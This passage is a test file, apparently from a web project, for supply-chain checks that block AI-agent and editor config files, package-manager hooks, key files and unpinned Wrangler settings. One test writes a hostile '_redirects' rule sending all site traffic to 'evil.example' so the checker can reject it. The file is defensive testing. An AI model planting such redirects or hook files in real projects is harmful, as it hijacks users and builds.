// Testy kontrol dodávateľského reťazca v2 (ADR-0018, scripts/retazec.mjs): pre každé pravidlo prípad „prejde“ a „zlyhá“.
// Tests for supply-chain checks: every rule has a passing and a failing case; today's repository must pass.
// Chyby sa overujú aj podľa textu, aby test zlyhal, keby pravidlo chýbalo a chybu náhodou zachytilo iné.
import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import { copyFile, mkdir, mkdtemp, readFile, rm, symlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { describe, it } from 'node:test';
import { fileURLToPath } from 'node:url';

import { LINEARNE, pomerRastu } from '../packages/jadro/test/support/cas.ts';
import {
  ACTIONS, COMMANDS, DEPENDABOT, GITATTRIBUTES, SITE_FILES, WRANGLER_FILES, badCharacter, checkDependabot, checkGitattributes, checkModes,
  checkPaths, checkPnpmWorkspace, checkSiteFiles, checkWorkflow, checkWrangler, parseJsonc, parseStage, printable,
} from '../scripts/retazec.mjs';

const root = fileURLToPath(new URL('..', import.meta.url));
const read = (f) => readFile(join(root, f), 'utf8');
const expectError = (errors, pattern, label) => {
  assert.ok(errors.some((e) => pattern.test(e)), `${label}: očakávaná chyba ${pattern}, dostal som ${JSON.stringify(errors)}`);
};
// Nahradí presne jeden úsek – test, ktorý by nič nezmenil, zlyhá.
const replace = (text, from, to) => {
  assert.ok(text.includes(from), `vzor „${from}“ v texte chýba`);
  return text.replace(from, to);
};

describe('zakázané cesty / forbidden paths (P0-8)', () => {
  it('dnešný repozitár prejde / today\'s repository passes', () => {
    const git = execFileSync('git', ['ls-files', '-z', '--cached', '--others', '--exclude-standard'], { cwd: root, encoding: 'utf8' });
    const files = git.split('\0').filter(Boolean);
    assert.ok(files.includes('CLAUDE.md') && files.includes('.github/workflows/ci.yml'));
    assert.deepEqual(checkPaths(files), []);
  });

  it('povolené cesty / allowed paths', () => {
    const ok = [
      'CLAUDE.md', '.editorconfig', '.gitattributes', '.gitignore', '.github/CODEOWNERS', '.github/dependabot.yml',
      '.github/workflows/ci.yml', '.github/workflows/tyzden.yaml', 'site/.well-known/security.txt', 'wrangler.jsonc',
      'packages/verejna/wrangler.jsonc', 'packages/jadro/src/agents.ts', 'docs/claude-md.txt', 'docs/adr/0018-x.md',
    ];
    assert.deepEqual(checkPaths(ok), []);
  });

  // Každá položka zoznamu: cesta a text dôvodu, ktorý musí chyba obsahovať.
  const cases = [
    ['.claude/settings.json', /Claude Code/],
    ['packages/jadro/.claude/commands/x.md', /Claude Code/],
    ['.vscode/tasks.json', /VS Code/],
    ['.devcontainer/devcontainer.json', /vývojový kontajner/],
    ['.devcontainer.json', /vývojový kontajner/],
    ['.idea/workspace.xml', /JetBrains/],
    ['.cursor/rules/x.mdc', /Cursor/],
    ['.cursorrules', /Cursor/],
    ['.gemini/settings.json', /Gemini CLI/],
    ['.codex/config.toml', /Codex/],
    ['.windsurf/rules/x.md', /Windsurf/],
    ['.windsurfrules', /Windsurf/],
    ['.mcp.json', /MCP/],
    ['packages/verejna/.mcp.json', /MCP/],
    ['prometeum.code-workspace', /pracovný priestor/],
    ['.envrc', /direnv/],
    ['.husky/pre-commit', /husky/],
    ['.pre-commit-config.yaml', /pre-commit/],
    ['CLAUDE.local.md', /osobné pokyny/],
    ['AGENTS.md', /iné AI nástroje/],
    ['packages/jadro/AGENTS.md', /iné AI nástroje/],
    ['GEMINI.md', /Gemini/],
    ['packages/jadro/CLAUDE.md', /len v koreni/],
    ['docs/CLAUDE.md', /len v koreni/],
    ['AGENT.md', /iné AI nástroje/],
    ['AGENTS.override.md', /Codex/],
    ['packages/jadro/agents.OVERRIDE.md', /Codex/],
    ['QWEN.md', /Qwen Code/],
    ['WARP.md', /Warp/],
    ['opencode.json', /opencode/],
    ['Opencode.JSONC', /opencode/],
    ['crush.json', /Crush/],
    ['CRUSH.md', /Crush/],
    ['packages/jadro/crush.md', /Crush/],
    ['devbox.json', /devbox/],
    ['devbox.lock', /devbox/],
    ['mise.toml', /mise/],
    ['MISE.local.toml', /mise/],
    ['.mise.toml', /mise/],
    ['nastroje/akcia/action.yml', /lokálna akcia/],
    ['Action.YAML', /lokálna akcia/],
    // Veľkosť písmen a bodky či medzery na konci (Windows, macOS).
    ['.Claude/settings.json', /Claude Code/],
    ['.VSCODE/tasks.json', /VS Code/],
    ['.claude. /settings.json', /Claude Code/],
    ['Agents.md', /iné AI nástroje/],
    ['claude.md', /len v koreni/],
    ['CLAUDE.md.', /len v koreni/],
    // Konfigurácia Wranglera len v kontrolovaných súboroch.
    ['wrangler.json', /Wranglera/],
    ['wrangler.toml', /Wranglera/],
    ['packages/jadro/wrangler.jsonc', /Wranglera/],
    ['packages/citac/src/wrangler.jsonc', /Wranglera/],
    ['packages/citac/wrangler.toml', /Wranglera/],
    ['Wrangler.jsonc', /Wranglera/],
    // .github len CODEOWNERS, dependabot.yml a workflows.
    ['.github/copilot-instructions.md', /v \.github\//],
    ['.github/actions/x/index.js', /v \.github\//],
    ['.github/workflows/vnorene/x.yml', /v \.github\//],
    // Ostatné cesty s bodkou (biely zoznam).
    ['.gitmodules', /mimo bieleho zoznamu/],
    ['.npmignore', /mimo bieleho zoznamu/],
    ['.zed/settings.json', /mimo bieleho zoznamu/],
    ['.kiro/hooks/x.json', /mimo bieleho zoznamu/],
    ['.wrangler/deploy/config.json', /mimo bieleho zoznamu/],
    ['packages/jadro/.gitignore', /mimo bieleho zoznamu/],
    ['.GitHub/workflows/x.yml', /mimo bieleho zoznamu/],
    ['site/.hidden', /mimo bieleho zoznamu/],
    // pnpm číta pluginy z node_modules/.pnpm-config (V1). / pnpm loads plugins from node_modules.
    ['node_modules/pnpm-plugin-x/pnpmfile.cjs', /node_modules do repozitára nepatrí/],
    ['node_modules/.pnpm-config/pnpm-plugin-x/package.json', /node_modules do repozitára nepatrí/],
    ['packages/jadro/Node_Modules/x.js', /node_modules do repozitára nepatrí/],
    // Správca balíkov (K3-N3, N4): vnorený workspace prinesie vlastné háky, iný manifest kontrola nečíta.
    ['packages/jadro/pnpm-workspace.yaml', /smie byť len v koreni \(vnorený/],
    ['PNPM-Workspace.yaml', /smie byť len v koreni \(vnorený/],
    ['docs/pnpm-workspace.yml', /smie byť len v koreni \(vnorený/],
    ['.pnpmfile.cjs', /pnpmfile sú zakázané/],
    ['packages/jadro/.pnpmfile.mjs', /pnpmfile sú zakázané/],
    ['pnpmfile.js', /pnpmfile sú zakázané/],
    ['packages/jadro/pnpmfile', /pnpmfile sú zakázané/],
    ['packages/zly/package.yaml', /manifest balíka je len package\.json/],
    ['package.json5', /manifest balíka je len package\.json/],
    ['packages/zly/Package.YML', /manifest balíka je len package\.json/],
    ['packages/zly/Package.json', /názov musí byť presne „package\.json“/],
    ['Pnpm-lock.yaml', /názov musí byť presne „pnpm-lock\.yaml“/],
    ['packages/jadro/pnpm-lock.yaml', /pnpm-lock\.yaml smie byť len v koreni/],
    ['packages/jadro/.npmrc', /patria len do pnpm-workspace\.yaml/],
    ['.yarnrc.yml', /patria len do pnpm-workspace\.yaml/],
    ['packages/jadro/binding.gyp', /node-gyp/],
    // Iní správcovia balíkov kdekoľvek (O-4); súbory s bodkou zachytí biely zoznam. / Other package managers, anywhere.
    ...['yarn.lock', 'package-lock.json', 'npm-shrinkwrap.json', 'bun.lock', 'bun.lockb', 'bunfig.toml', 'deno.json', 'deno.jsonc', 'deno.lock'].flatMap((meno) => [
      [meno, /iného správcu balíkov/], [`packages/jadro/${meno}`, /iného správcu balíkov/], [`docs/x/${meno[0].toUpperCase()}${meno.slice(1)}`, /iného správcu balíkov/],
    ]),
    ['.yarnrc', /patria len do pnpm-workspace\.yaml/],
    ...['.yarnrc.json', 'packages/jadro/.yarnrc.cjs', '.pnp.cjs', '.pnp.loader.mjs', 'packages/jadro/.pnp.data.json', '.yarn/releases/yarn.cjs', 'site/.well-known/.pnp.cjs'].map((cesta) => [cesta, /mimo bieleho zoznamu/]),
    // Kľúče a premenné prostredia (K3-N11).
    ['docs/kluc.pem', /súbor s kľúčom/],
    ['docs/Kluc.PEM', /súbor s kľúčom/],
    ['nastroje/podpis.key', /súbor s kľúčom/],
    ['prod.env', /súbor s kľúčom/],
    ['packages/verejna/prod.env.local', /súbor s kľúčom/],
    ['.env', /súbor s kľúčom/],
    ['docs/id_ed25519', /súbor s kľúčom/],
    // Len viditeľné ASCII (K3-N15) – inak sa zakázané meno dá zapísať tak, že ho zoznam nespozná.
    ['AGENTS\u200c.md', /viditeľné znaky ASCII/],
    ['docs/čaj.md', /viditeľné znaky ASCII/],
    ['docs/a\nb.md', /viditeľné znaky ASCII/],
    ['docs/a\u0007.md', /viditeľné znaky ASCII/],
    ['docs/x\\.claude\\settings.json', /Windows v mene/],
    ['AGENTS.md:prud', /Windows v mene/],
  ];
  for (const [path, reason] of cases) {
    it(`odmietne ${JSON.stringify(path)}`, () => {
      const errors = checkPaths([path]);
      assert.equal(errors.length, 1, JSON.stringify(errors));
      assert.ok(errors[0].startsWith(`${path}: zakázaná cesta – `), errors[0]);
      // Dôvod sa porovnáva bez cesty – inak by „mise“ našlo samo meno súboru.
      assert.match(errors[0].slice(path.length + ': zakázaná cesta – '.length), reason, path);
    });
  }

  it('podobné, ale neškodné mená prejdú / similar harmless names pass', () => {
    assert.deepEqual(checkPaths([
      'package.json', 'pnpm-workspace.yaml', 'pnpm-lock.yaml', 'packages/jadro/package.json', 'packages/jadro/src/pnpmfiles.ts',
      'docs/package.md', 'docs/kluce.md', 'packages/jadro/src/env.ts', 'docs/environment.md', 'docs/s medzerou.md',
    ]), []);
  });

  it('výpis neprenesie riadiace znaky / output never carries control characters', () => {
    assert.equal(printable('docs/a\n::error::b\u200c\u001b[31m'), 'docs/a\\u{a}::error::b\\u{200c}\\u{1b}[31m');
    assert.equal(printable('zakázaná cesta – „x“'), 'zakázaná cesta – „x“');
  });
});

describe('site/ – presný zoznam súborov / file allowlist (K3-N6)', () => {
  it('dnešné súbory prejdú a zoznam nemá nič navyše', () => {
    const files = execFileSync('git', ['ls-files', '-z', 'site'], { cwd: root, encoding: 'utf8' }).split('\0').filter(Boolean);
    assert.ok(files.length > 20);
    assert.deepEqual(checkSiteFiles(files), []);
    for (const f of SITE_FILES) assert.ok(files.includes(`site/${f}`), f);
    // Mimo site/ kontrola nič nehlási. / Nothing outside site/ is reported.
    assert.deepEqual(checkSiteFiles(['docs/_redirects', 'packages/jadro/src/x.js']), []);
  });

  it('_redirects, _worker.js a .assetsignore majú vlastný dôvod', () => {
    expectError(checkSiteFiles(['site/_redirects']), /^site\/_redirects: zakázaný súbor – presmeroval by/, '_redirects');
    expectError(checkSiteFiles(['site/_Redirects.']), /zakázaný súbor – presmeroval by/, 'veľkosť písmen');
    expectError(checkSiteFiles(['site/_worker.js']), /zakázaný súbor – brána je bez kódu/, '_worker.js');
    expectError(checkSiteFiles(['site/.assetsignore']), /zakázaný súbor – menil by zoznam/, '.assetsignore');
  });

  // Wrangler nahráva disk, nie git: ignorovaný súbor politika nevidí, check-site.mjs áno. / Ignored files count too.
  it('check-site.mjs nájde aj ignorovaný súbor', { timeout: 60_000 }, async () => {
    const tmp = await mkdtemp(join(tmpdir(), 'prometeum-site-'));
    try {
      const files = execFileSync('git', ['ls-files', '-z', 'site', 'scripts', 'packages/jadro/src', 'packages/verejna/src'], { cwd: root, encoding: 'utf8' }).split('\0').filter(Boolean);
      for (const f of files) {
        await mkdir(dirname(join(tmp, f)), { recursive: true });
        await copyFile(join(root, f), join(tmp, f));
      }
      const run = () => spawnSync(process.execPath, [join(tmp, 'scripts', 'check-site.mjs')], { cwd: tmp, encoding: 'utf8' });
      // Údaje, ktoré ešte len doplní vlastník, sa v kópii vyplnia. / Fill the owner's placeholders in the copy.
      for (const f of files.filter((x) => x.endsWith('.html'))) {
        await writeFile(join(tmp, f), (await readFile(join(tmp, f), 'utf8')).replace(/\[[^[\]]*\]/g, 'Vyplnené'));
      }
      const ok = run();
      assert.equal(ok.status, 0, ok.stderr);
      // Zástupný text a chýbajúca stránka z päty portálov (audit V2). / A placeholder and a missing footer page.
      const ochrana = join(tmp, 'site', 'ochrana-udajov', 'index.html');
      await writeFile(ochrana, (await readFile(ochrana, 'utf8')).replace('Vyplnené', '[PREVÁDZKOVATEĽ]').replace('</main>', '<p>[PREVÁDZKOVATEĽ]</p></main>'));
      await rm(join(tmp, 'site', 'en', 'nahlasit-chybu', 'index.html'));
      const nevyplnene = run();
      assert.equal(nevyplnene.status, 1);
      assert.match(nevyplnene.stderr, /ochrana-udajov\/index\.html: zástupný text \[PREVÁDZKOVATEĽ\]/);
      assert.match(nevyplnene.stderr, /Chýba jazyková verzia en: site\/en\/nahlasit-chybu\/index\.html/);
      await writeFile(join(tmp, 'site', 'zaznam.log'), 'x\n');
      await writeFile(join(tmp, 'site', '_redirects'), '/* https://evil.example/:splat 302\n');
      const bad = run();
      assert.equal(bad.status, 1);
      assert.match(bad.stderr, /site\/zaznam\.log: súbor nie je v zozname povolených/);
      assert.match(bad.stderr, /site\/_redirects: zakázaný súbor/);
    } finally {
      await rm(tmp, { recursive: true, force: true });
    }
  });

  it('iná prípona, veľké písmená, iné miesto či meno zlyhá', () => {
    const hash = '0123456789abcdef';
    assert.deepEqual(checkSiteFiles([`site/assets/portal.${hash}.css`, `site/assets/ikona-x.${hash}.svg`, `site/assets/pismo.${hash}.woff2`]), []);
    for (const f of [
      'site/stranka.htm', 'site/Stranka.HTML', 'site/index.HTML', 'site/nova.html', 'site/skript.js', 'site/x.xhtml', 'site/obrazok.svg', 'site/styl.css',
      'site/de/index.html', 'site/_headers.txt', 'site/cs/_headers', 'Site/index.html', 'site/desktop.ini', 'site/.well-known/x.txt',
      `site/assets/portal.${hash}.js`, `site/assets/portal.${hash}.CSS`, `site/assets/Portal.${hash}.css`, 'site/assets/portal.css',
      `site/assets/x/portal.${hash}.css`, `site/assets/portal.${hash}.html`,
    ]) {
      expectError(checkSiteFiles([f]), /súbor nie je v zozname povolených pre site\//, f);
    }
  });
});

describe('režimy súborov / file modes', () => {
  it('len bežné súbory', () => {
    assert.deepEqual(checkModes([{ path: 'a', mode: '100644' }, { path: 'b', mode: '100755' }]), []);
    expectError(checkModes([{ path: 'site/x.txt', mode: '120000' }]), /^site\/x\.txt: symbolický odkaz/, 'odkaz');
    expectError(checkModes([{ path: 'vendor/x', mode: '160000' }]), /^vendor\/x: podmodul/, 'podmodul');
    expectError(checkModes([{ path: 'x', mode: '040000' }]), /^x: nie je bežný súbor \(režim 040000\)/, 'adresár');
  });

  it('číta výstup git ls-files -s -z', () => {
    const sha = 'a'.repeat(40);
    assert.deepEqual(parseStage(`100644 ${sha} 0\tsite/a b.txt\u0000120000 ${sha} 0\tx\ny\u0000`), [
      { path: 'site/a b.txt', mode: '100644' },
      { path: 'x\ny', mode: '120000' },
    ]);
    assert.deepEqual(parseStage('nezmysel\u0000'), [{ path: 'nezmysel', mode: 'nečitateľný' }]);
    expectError(checkModes(parseStage('nezmysel\u0000')), /nie je bežný súbor \(režim nečitateľný\)/, 'nečitateľný');
  });
});

describe('čítač JSONC / JSONC reader', () => {
  it('prečíta JSON s komentármi a nechá ich znaky v reťazcoch', () => {
    const text = '// úvod\n{ /* blok */ "a": "http://x/*y*/", "b": "// nie komentár", "c": [1, -2.5e3, true, false, null],\n'
      + '"d": { "e": "\\u0041\\n" }, "f": [], "g": {} } // koniec';
    assert.deepEqual(parseJsonc(text), { a: 'http://x/*y*/', b: '// nie komentár', c: [1, -2500, true, false, null], d: { e: 'A\n' }, f: [], g: {} });
  });

  it('prečíta dnešné súbory wrangler.jsonc', async () => {
    const verejna = parseJsonc(await read('packages/verejna/wrangler.jsonc'));
    assert.equal(verejna.name, 'prometeum-verejna');
    assert.deepEqual(verejna.assets.run_worker_first, ['/*', '!/assets/*', '!/favicon.svg']);
    assert.deepEqual(verejna.services, [{ binding: 'CITAC', service: 'prometeum-citac' }]);
    assert.equal(Object.hasOwn(verejna, 'r2_buckets'), false);
    assert.deepEqual(verejna.limits, { cpu_ms: 50 });
    assert.equal(parseJsonc(await read('wrangler.jsonc')).workers_dev, false);
  });

  const bad = [
    ['{"a": 1,}', /čiarka pred „}“/],
    ['[1, 2,]', /čiarka pred „]“/],
    ['{"a": 1, "a": 2}', /dvakrát/],
    ['{"__proto__": {"x": 1}}', /__proto__/],
    ['{"a": 1} /* koniec', /neukončený komentár/],
    ['{"a": "bez konca}', /neplatný reťazec/],
    ["{'a': 1}", /kľúč v úvodzovkách/],
    ['{"a" 1}', /očakávam „:“/],
    ['{"a": 1 "b": 2}', /očakávam „,“ alebo „}“/],
    ['[1 2]', /očakávam „,“ alebo „]“/],
    ['{"a": tru}', /neočakávaný znak/],
    ['{"a": 1} x', /text za koncom/],
    ['{"a": "\\x41"}', /neplatný reťazec/],
    [`${'['.repeat(30)}${']'.repeat(30)}`, /hlboké vnorenie/],
    ['{"a": 1}\r\n', /U\+000D/],
    ['// komentár\u2028"x"\n{}', /U\+2028/],
    ['{"a": "\u202e"}', /U\+202E/],
    ['\ufeff{}', /U\+FEFF/],
    ['{"a": 1}\u00a0', /U\+00A0/],
    ['// komentár\u00a0s NBSP\n{}', /U\+00A0/],
    ['{"a":\u30001}', /U\+3000/],
  ];
  for (const [text, pattern] of bad) {
    it(`odmietne ${JSON.stringify(text).slice(0, 40)}`, () => {
      assert.throws(() => parseJsonc(text), (e) => e instanceof SyntaxError && pattern.test(e.message));
    });
  }

  it('hlási riadok zakázaného znaku', () => {
    assert.equal(badCharacter('a\nb'), null);
    assert.match(badCharacter('a\n\tb\n\u200b'), /^riadok 3: zakázaný znak U\+200B/);
  });
});

describe('wrangler.jsonc (P0-6)', () => {
  const ROOT = 'wrangler.jsonc';
  const VEREJNA = 'packages/verejna/wrangler.jsonc';
  // Variant dnešného súboru: zmena objektu a zápis ako JSON (platné JSONC).
  const variant = async (file, change) => {
    const cfg = parseJsonc(await read(file));
    change(cfg);
    return checkWrangler(JSON.stringify(cfg, null, 2), file);
  };

  it('dnešné súbory prejdú / today\'s files pass', async () => {
    for (const f of WRANGLER_FILES) assert.deepEqual(checkWrangler(await read(f), f), [], f);
  });

  it('neznámy súbor a nečitateľný obsah', async () => {
    expectError(checkWrangler('{}', 'packages/jadro/wrangler.jsonc'), /neznámy konfiguračný súbor/, 'súbor');
    expectError(checkWrangler('{"a": 1,}', ROOT), /nedá sa prečítať – riadok 1: čiarka/, 'JSONC');
    expectError(checkWrangler('[]', ROOT), /koreň musí byť objekt/, 'koreň');
  });

  for (const key of ['workers_dev', 'preview_urls', 'send_metrics']) {
    it(`${key} musí byť výslovne false`, async () => {
      for (const file of WRANGLER_FILES) {
        expectError(await variant(file, (c) => { c[key] = true; }), new RegExp(`${key} musí byť výslovne false`), file);
        expectError(await variant(file, (c) => { delete c[key]; }), new RegExp(`${key} musí byť výslovne false`), file);
      }
    });
  }

  it('kľúč cache nikde (Workers Cache)', async () => {
    expectError(await variant(VEREJNA, (c) => { c.cache = { enabled: true }; }), /„cache“ je zakázaný – Workers Cache/, 'koreň');
    expectError(await variant(ROOT, (c) => { c.assets.cache = true; }), /„assets\.cache“ je zakázaný/, 'vnorený');
    expectError(await variant(VEREJNA, (c) => { c.routes[0].cache = 1; }), /„routes\[0\]\.cache“ je zakázaný/, 'v zozname');
  });

  it('neznámy kľúč najvyššej úrovne / unknown top-level key', async () => {
    for (const key of ['env', 'kv_namespaces', 'd1_databases', 'r2_buckets', 'compatibility_flags']) {
      expectError(await variant(VEREJNA, (c) => { c[key] = []; }), new RegExp(`neznámy kľúč „${key}“`), key);
    }
    // Brána ostáva statická: bez kódu, premenných a R2 (ADR-0013).
    for (const key of ['main', 'vars', 'r2_buckets', 'limits']) {
      expectError(await variant(ROOT, (c) => { c[key] = {}; }), new RegExp(`neznámy kľúč „${key}“`), key);
    }
  });

  it('väzba statických súborov len ASSETS', async () => {
    assert.deepEqual(await variant(ROOT, (c) => { c.assets.binding = 'ASSETS'; }), []);
    expectError(await variant(ROOT, (c) => { delete c.assets; }), /assets\.directory musí byť presne „\.\/site“/, 'bez assets');
    expectError(await variant(VEREJNA, (c) => { c.assets.binding = 'SUBORY'; }), /len ASSETS/, 'binding');
    expectError(await variant(VEREJNA, (c) => { c.assets = 'site'; }), /assets musí byť objekt/, 'assets');
    expectError(await variant(VEREJNA, (c) => { c.assets = null; }), /assets musí byť objekt/, 'null');
  });

  it('run_worker_first len zo zoznamu vzorov', async () => {
    assert.deepEqual(await variant(VEREJNA, (c) => { c.assets.run_worker_first = ['/*', '!/assets/*', '!/favicon.svg']; }), []);
    for (const v of [false, ['/*'], ['/*', '!/favicon.svg', '!/assets/*'], ['/*', '!/assets/*', '!/favicon.svg', '!/x']]) {
      expectError(await variant(VEREJNA, (c) => { c.assets.run_worker_first = v; }), /run_worker_first .* nie je v zozname/, JSON.stringify(v));
    }
    expectError(await variant(ROOT, (c) => { c.assets.run_worker_first = true; }), /run_worker_first true nie je v zozname/, 'brána');
  });

  it('assets.directory presne dnešná hodnota', async () => {
    for (const d of ['site', './site/', './site/../site', './.git', '.', '/home/x/site', '../../site', 1]) {
      expectError(await variant(ROOT, (c) => { c.assets.directory = d; }), /assets\.directory musí byť presne „\.\/site“/, String(d));
    }
    expectError(await variant(ROOT, (c) => { delete c.assets.directory; }), /assets\.directory musí byť presne/, 'chýba');
    for (const d of ['../../site/', '../../.git', './site', '/site', '../..']) {
      expectError(await variant(VEREJNA, (c) => { c.assets.directory = d; }), /assets\.directory musí byť presne „\.\.\/\.\.\/site“/, d);
    }
  });

  it('run_worker_first nesmie vo verejnom Workeri chýbať', async () => {
    expectError(await variant(VEREJNA, (c) => { delete c.assets.run_worker_first; }), /run_worker_first chýba/, 'chýba');
    expectError(await variant(VEREJNA, (c) => { delete c.assets; }), /run_worker_first chýba/, 'bez assets');
  });

  // Vstup mimo src/ by obišiel kontrolu „R2 len na čítanie“ (Strážca S2). / The entry point is pinned.
  it('main verejného Workera len src/index.ts', async () => {
    for (const main of ['vstup.ts', './src/index.ts', 'src/handler.ts', '../laboratorium/worker/vstup.mjs', undefined]) {
      expectError(await variant(VEREJNA, (c) => { c.main = main; }), /main musí byť presne „src\/index\.ts“/, String(main));
    }
    expectError(await variant(ROOT, (c) => { c.main = 'src/index.ts'; }), /neznámy kľúč „main“/, 'brána');
  });

  it('name pripnuté na dnešné mená Workerov', async () => {
    expectError(await variant(ROOT, (c) => { c.name = 'prometeum-verejna'; }), /name musí byť „prometeum-pripravujeme“/, 'brána');
    expectError(await variant(VEREJNA, (c) => { delete c.name; }), /name musí byť „prometeum-verejna“/, 'chýba');
  });

  it('neznáme kľúče v assets a routes[]', async () => {
    expectError(await variant(VEREJNA, (c) => { c.assets.serve_directly = true; }), /neznámy kľúč „assets\.serve_directly“/, 'assets');
    expectError(await variant(ROOT, (c) => { c.assets.run_worker_first = undefined; c.assets.x = 1; }), /neznámy kľúč „assets\.x“/, 'brána');
    expectError(await variant(VEREJNA, (c) => { c.routes[0].zone_id = 'x'; }), /neznámy kľúč „routes\[0\]\.zone_id“/, 'routes');
  });

  it('routes len z bieleho zoznamu', async () => {
    assert.deepEqual(await variant(ROOT, (c) => { delete c.routes; }), []);
    const bad = [
      [ROOT, (c) => { c.routes = [{ pattern: 'prometeum.app/*', zone_name: 'prometeum.app' }]; }],
      [ROOT, (c) => { c.routes.push({ pattern: 'www.prometeum.app', custom_domain: true }); }],
      [VEREJNA, (c) => { delete c.routes; }],
      [VEREJNA, (c) => { c.routes = [{ pattern: 'prometeum.app/*', zone_name: 'prometeum.app' }]; }],
      [VEREJNA, (c) => { c.routes[0].custom_domain = true; }],
      [VEREJNA, (c) => { c.routes = 'x'; }],
    ];
    for (const [file, change] of bad) expectError(await variant(file, change), /routes nie sú v zozname povolených hodnôt/, file);
  });

  it('limits len { cpu_ms: 50 } vo verejnom Workeri', async () => {
    assert.deepEqual(await variant(VEREJNA, (c) => { c.limits = { cpu_ms: 50 }; }), []);
    for (const v of [{ cpu_ms: 100 }, { cpu_ms: 50, subrequests: 10 }, {}, null]) {
      expectError(await variant(VEREJNA, (c) => { c.limits = v; }), /limits smie byť len/, JSON.stringify(v));
    }
  });

  it('bajty: prísne UTF-8, BOM sa neodstráni', async () => {
    const bytes = Buffer.from(await read(VEREJNA), 'utf8');
    assert.deepEqual(checkWrangler(bytes, VEREJNA), []);
    expectError(checkWrangler(Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), bytes]), VEREJNA), /U\+FEFF/, 'BOM');
    expectError(checkWrangler(Buffer.from([0x7b, 0xc3, 0x7d]), VEREJNA, 'x (pracovná kópia)'), /^x \(pracovná kópia\): súbor nie je platné UTF-8/, 'UTF-8');
    expectError(checkWrangler('{}', VEREJNA, 'x (pracovná kópia)'), /^x \(pracovná kópia\): name musí byť/, 'label');
  });

  it('premenné len PLATFORM_DOMAIN ako reťazec', async () => {
    expectError(await variant(VEREJNA, (c) => { c.vars.TOKEN = 'x'; }), /premenná „TOKEN“ nie je povolená/, 'nová');
    expectError(await variant(VEREJNA, (c) => { c.vars.PLATFORM_DOMAIN = 1; }), /premenná „PLATFORM_DOMAIN“ nie je povolená/, 'typ');
    expectError(await variant(VEREJNA, (c) => { c.vars = []; }), /vars musí byť objekt/, 'tvar');
    assert.deepEqual(await variant(VEREJNA, (c) => { delete c.vars; }), []);
    expectError(await variant(VEREJNA, (c) => { c.vars = null; }), /vars musí byť objekt/, 'null');
  });

  it('R2 len ZVEREJNENE → prometeum-tlac v EÚ a len v čítači', async () => {
    const CITAC = 'packages/citac/wrangler.jsonc';
    const ok = { binding: 'ZVEREJNENE', bucket_name: 'prometeum-tlac', jurisdiction: 'eu' };
    assert.deepEqual(await variant(CITAC, (c) => { c.r2_buckets = [ok]; }), []);
    const bad = [
      { ...ok, bucket_name: 'prometeum-koncepty' },
      { ...ok, binding: 'KONCEPTY' },
      { binding: 'ZVEREJNENE', bucket_name: 'prometeum-tlac' },
      { ...ok, preview_bucket_name: 'x' },
    ];
    for (const b of bad) {
      expectError(await variant(CITAC, (c) => { c.r2_buckets = [b]; }), /väzba R2 č\. 1 nie je povolená/, JSON.stringify(b));
    }
    expectError(await variant(CITAC, (c) => { c.r2_buckets = [ok, ok]; }), /väzba R2 č\. 2 nie je povolená/, 'dvakrát');
    expectError(await variant(CITAC, (c) => { c.r2_buckets = ok; }), /r2_buckets musí byť zoznam/, 'tvar');
    expectError(await variant(CITAC, (c) => { c.r2_buckets = null; }), /r2_buckets musí byť zoznam/, 'null');
    // Jediný držiteľ väzby; ani prázdny zoznam inde. / A single holder of the binding; not even an empty list elsewhere.
    for (const file of WRANGLER_FILES.filter((f) => f !== CITAC)) {
      assert.equal(Object.hasOwn(parseJsonc(await read(file)), 'r2_buckets'), false, file);
      for (const r2 of [[ok], []]) expectError(await variant(file, (c) => { c.r2_buckets = r2; }), /väzbu R2 smie mať len čítač packages\/citac/, file);
    }
  });

  it('služba vo verejnom Workeri presne CITAC → prometeum-citac', async () => {
    const ok = { binding: 'CITAC', service: 'prometeum-citac' };
    for (const services of [undefined, [], [{ ...ok, service: 'prometeum-verejna' }], [{ ...ok, binding: 'SLUZBA' }], [{ ...ok, entrypoint: 'Iny' }], [ok, { binding: 'KLUCE', service: 'prometeum-kluce' }], ok]) {
      expectError(await variant(VEREJNA, (c) => { c.services = services; }), /services musí byť presne/, JSON.stringify(services));
    }
    expectError(await variant(ROOT, (c) => { c.services = [ok]; }), /neznámy kľúč „services“/, 'brána');
  });

  // K1-N6: chyby sa zapisujú, záznam o každej požiadavke (s adresou) a trasovanie nie. / Errors yes, request logs no.
  it('observability presne: hlásenia áno, adresy požiadaviek nie', async () => {
    const { observability } = parseJsonc(await read(VEREJNA));
    assert.equal(observability.enabled, true);
    assert.equal(observability.logs.invocation_logs, false);
    assert.equal(observability.redact_query_string, true);
    for (const [label, change] of [
      ['chýba', (c) => { delete c.observability; }],
      ['vypnuté', (c) => { c.observability.enabled = false; }],
      ['záznam požiadaviek', (c) => { c.observability.logs.invocation_logs = true; }],
      ['záznam požiadaviek predvolene', (c) => { delete c.observability.logs.invocation_logs; }],
      ['dotaz v adrese', (c) => { delete c.observability.redact_query_string; }],
      ['trasovanie', (c) => { c.observability.traces.enabled = true; }],
      ['iný cieľ', (c) => { c.observability.logs.destinations = ['x']; }],
      ['null', (c) => { c.observability = null; }],
    ]) {
      expectError(await variant(VEREJNA, change), /observability musí byť presne/, label);
    }
    expectError(await variant(ROOT, (c) => { c.observability = { enabled: true }; }), /neznámy kľúč „observability“/, 'brána');
  });

  // Čítač R2 (ADR-0016, bod 8): presne dnešný súbor – bez adresy a bez čohokoľvek navyše. / Exactly today's file.
  it('čítač: žiadna adresa, statika, premenné ani iná väzba', async () => {
    const CITAC = 'packages/citac/wrangler.jsonc';
    const { $schema, compatibility_date: datum, ...cfg } = parseJsonc(await read(CITAC));
    assert.ok($schema && datum);
    assert.deepEqual(cfg, {
      name: 'prometeum-citac',
      main: 'src/index.ts',
      send_metrics: false,
      r2_buckets: [{ binding: 'ZVEREJNENE', bucket_name: 'prometeum-tlac', jurisdiction: 'eu' }],
      limits: { cpu_ms: 50 },
      observability: parseJsonc(await read(VEREJNA)).observability,
      workers_dev: false,
      preview_urls: false,
    });
    expectError(await variant(CITAC, (c) => { c.routes = [{ pattern: '*.prometeum.app/*', zone_name: 'prometeum.app' }]; }), /routes nie sú v zozname/, 'routes');
    for (const kluc of ['route', 'routes', 'assets', 'vars', 'services', 'kv_namespaces', 'd1_databases', 'triggers', 'env', 'compatibility_flags', 'tail_consumers', 'secrets_store_secrets']) {
